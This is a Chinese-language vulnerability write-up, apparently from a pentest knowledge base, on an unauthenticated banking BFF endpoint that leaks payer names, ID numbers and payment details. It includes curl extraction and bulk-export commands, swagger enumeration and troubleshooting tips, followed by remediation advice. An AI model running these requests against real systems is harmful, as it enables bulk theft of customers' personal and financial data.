# OBE 收款 BFF cobros-recibidos 匿名泄露「已收款」明细（含付款人 PII）

> 本条是 kb#1284（/obe/modulos/cobros/recaudaciones BFF 整族缺鉴权）的**已识别付款人数据集**实证补充，
> 与 kb#1297（`cobros-sin-identificar-archivo`，未识别流水）是**不同端点、不同数据集**。
> 真实姓名、证件号、金额、网点号已脱敏为 `<REDACTED_*>`，只保留字段结构与统计口径。

## 0. 目标形态

- 企业网银 SPA：`https://<OBE_HOST>/obe/`
- 模块 BFF：`/obe/modulos/cobros/recaudaciones/api/v1/`（该实例 `/api/v1.0/` 亦可）
- 本条目端点：
  - 列表：`/cobros-recibidos?page=1&count=N`（JSON 分页）
  - 导出：`/cobros-recibidos-archivo`（按 Accept 协商出 XLSX）
  - 契约：`/swagger.json`（Bff Obe Recaudaciones 1.2.0）
- 后端 .NET BFF，服务端不校验会话，以固定默认身份上下文出数。

## 1. 前置

- 443 可达，零账号 / 零 Cookie / 零 Authorization / 零 token
- 有系统代理时必须 `curl --noproxy '*'`（Python：`requests.Session().trust_env = False`）
- 间隔 ≥3s；只取 1–2 页 + 一次导出，不反复全量拉生产库

## 2. 列表端点（判据主证据）

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
H='https://<OBE_HOST>'
curl -sS --noproxy '*' -A "$UA" -H 'Accept: application/json' \
  "$H/obe/modulos/cobros/recaudaciones/api/v1/cobros-recibidos?page=1&count=3"
```

```json
{
  "currentPage": 1,
  "pageCount": 693,
  "pageSize": 3,
  "rowCount": 2079,
  "data": [{
    "identificadorPublicacion": <int>,
    "idPago": <int>,
    "numeroDocumentoDeudor": "<REDACTED_DOC_11>",
    "denominacionDeudor": "<REDACTED_PERSONA>",
    "fechaPago": "2026-11-12T10:51:43",
    "importePagado": <REDACTED_IMPORTE>,
    "medioPagoPadre": "Pago En Supervielle",
    "detalleMedioPago": [
      "Sucursal: <NNN>",
      "Terminal: <NN>",
      "Nro Transacción: <20位流水>",
      "Instrumento de pago: EFE"
    ],
    "idEstadoPago": 3
  }]
}
```

判据：

- HTTP 200 + `Content-Type: application/json`（不是 HTML 首页）
- `data[]` 中出现真实个人姓名 + 11 位证件号 + 金额
- `rowCount` 与 `pageCount × pageSize` 量级自洽（693 × 3 ≈ 2079）
- 加大 `count`（100 / 1000）减少请求数；不要全量翻页

## 3. 导出端点（一次性拿全量）

```bash
curl -sS --noproxy '*' -A "$UA" -H 'Accept: text/csv' \
  "$H/obe/modulos/cobros/recaudaciones/api/v1/cobros-recibidos-archivo" \
  -o cobros-recibidos.xlsx -w '%{http_code} %{size_download} %{content_type}\n'
```

```text
200 74425 application/vnd.openxmlformats-officedocument.spreadsheetml.sheet
```

即：**请求写 `Accept: text/csv`，服务端回的是 XLSX**（文件头 `PK\x03\x04`）。不要因为没有 CSV 文本就判断失败。

解析与交叉核对：

```python
import openpyxl
wb = openpyxl.load_workbook('cobros-recibidos.xlsx', read_only=True)
ws = wb['Hoja1'] if 'Hoja1' in wb.sheetnames else wb.worksheets[0]
rows = list(ws.values)
print(len(rows))            # 2080 = 表头 + 2079 条
print(rows[0])              # 列名
```

列结构（表头，西语）：

| ID COBRO | CLIENTE/PAGADOR | DOCUMENTO | FECHA DE PAGO | IMPORTE | MEDIO DE PAGO | DESCRIPCIÓN | IDENTIFICADOR DE PAGO | IDENTIFICADORES | DETALLE | ESTADO |

一致性判据：导出文件数据行数 == JSON `rowCount`（本例 2,079 == 2,079）→ 排除「单端点伪造/截断」。

## 4. 契约端点（枚举面）

```bash
curl -sS --noproxy '*' -A "$UA" -H 'Accept: application/json' \
  "$H/obe/modulos/cobros/recaudaciones/api/v1/swagger.json" -o sw.json -w '%{http_code} %{size_download}\n'
```

```text
200 31535   # info.title = "Bff Obe Recaudaciones" 1.2.0，11 个端点
```

```python
import json
for p, ops in json.load(open('sw.json'))['paths'].items():
    for m, o in ops.items():
        print(m.upper(), p, '|', o.get('summary', ''))
```

用途：swagger 匿名可读 → 直接拿到全部数据导出端点（`*-archivo`）、写端点（`publicacion-manual` 等）与参数名，不用猜。

## 5. 与 sin-identificar 的区别（别混为一谈）

| | `cobros-recibidos` | `cobros-sin-identificar` |
|---|---|---|
| 语义 | 已收款、已识别到付款人的入账记录 | 已到账但未匹配到客户的流水 |
| 主键字段 | `numeroDocumentoDeudor` + `denominacionDeudor`（姓名/证件号） | 付款方 CUIT/企业名（企业为主） |
| 敏感面 | 个人 PII + 实付金额 + 网点/终端/交易流水号 | 企业资金流水 + 入账账号 |
| 本条实测规模 | 2,079 条 / 89 唯一姓名 / 76 唯一证件号 | 见 kb#1297 |

**注意坑**：kb#1284 记录该端点在早期一次测试里返回 `rowCount=0 / data=[]` —— 那只是当时服务端默认身份名下无记录，**不能当成有鉴权的证据**。本条实测同一端点有 2,079 条真实数据。

## 6. 失败排查

| 现象 | 原因 | 处置 |
|---|---|---|
| 200 但 body 是 HTML 首页 | 本机代理 / SPA fallback | 加 `--noproxy '*'`，核对 Content-Type |
| 401 / 403 | 打到 legacy `/obe/api/*` 网关，或已修复 | 核对路径为 `/obe/modulos/*/api/v1|v1.0/*` |
| `/api/v1/...` 404 | 该实例只挂 v1.0 或反之 | 两个版本号都试 |
| `rowCount=0` / `data=[]` | 默认身份名下无记录 | 换 `-archivo` 端点，或用同 BFF 其它数据集交叉判断 |
| 导出 500 `NullReferenceException` | 未带 Accept，后端解析协商分支为空 | 补 `Accept: text/csv` 或 `application/vnd.ms-excel` |
| 429 / 连接重置 | 速率过高 | 间隔 ≥4s，减少翻页 |

## 7. 量化口径（报告用）

- 记录总数、唯一付款人姓名数、唯一证件号数
- 金额合计 / 单笔最大
- 日期跨度、状态分布
- 本例：2,079 条；89 个唯一姓名；76 个唯一证件号；单笔最高 ARS 2,808,200.00；2021-09-27 ~ 2026-11-12

## 8. 影响与定级

- 读面：匿名拿到已识别付款人的姓名 + 证件号 + 实付金额 + 入账网点/终端/交易流水号 + 状态 → 客户 PII 与资金明细批量泄露，可用于社工、对账诈骗、伪造付款/收款通知。
- 导出面：一次请求拿全量（无需分页），属典型 bulk data export。
- 定级：high。若叠加同 BFF 的写端点（见 kb#1295 / kb#1304），应按 critical 综合评估。

## 9. 修复建议

- `/obe/modulos/*/api/**` 统一挂认证中间件，默认拒绝；
- 禁止服务端「默认身份上下文」回落到真实商户数据集；
- `*-archivo` 导出端点加主体归属校验 + 密钥/限流，禁止匿名全量导出；
- `swagger.json` 在生产环境关闭或加鉴权；
- 对导出行为加审计与配额。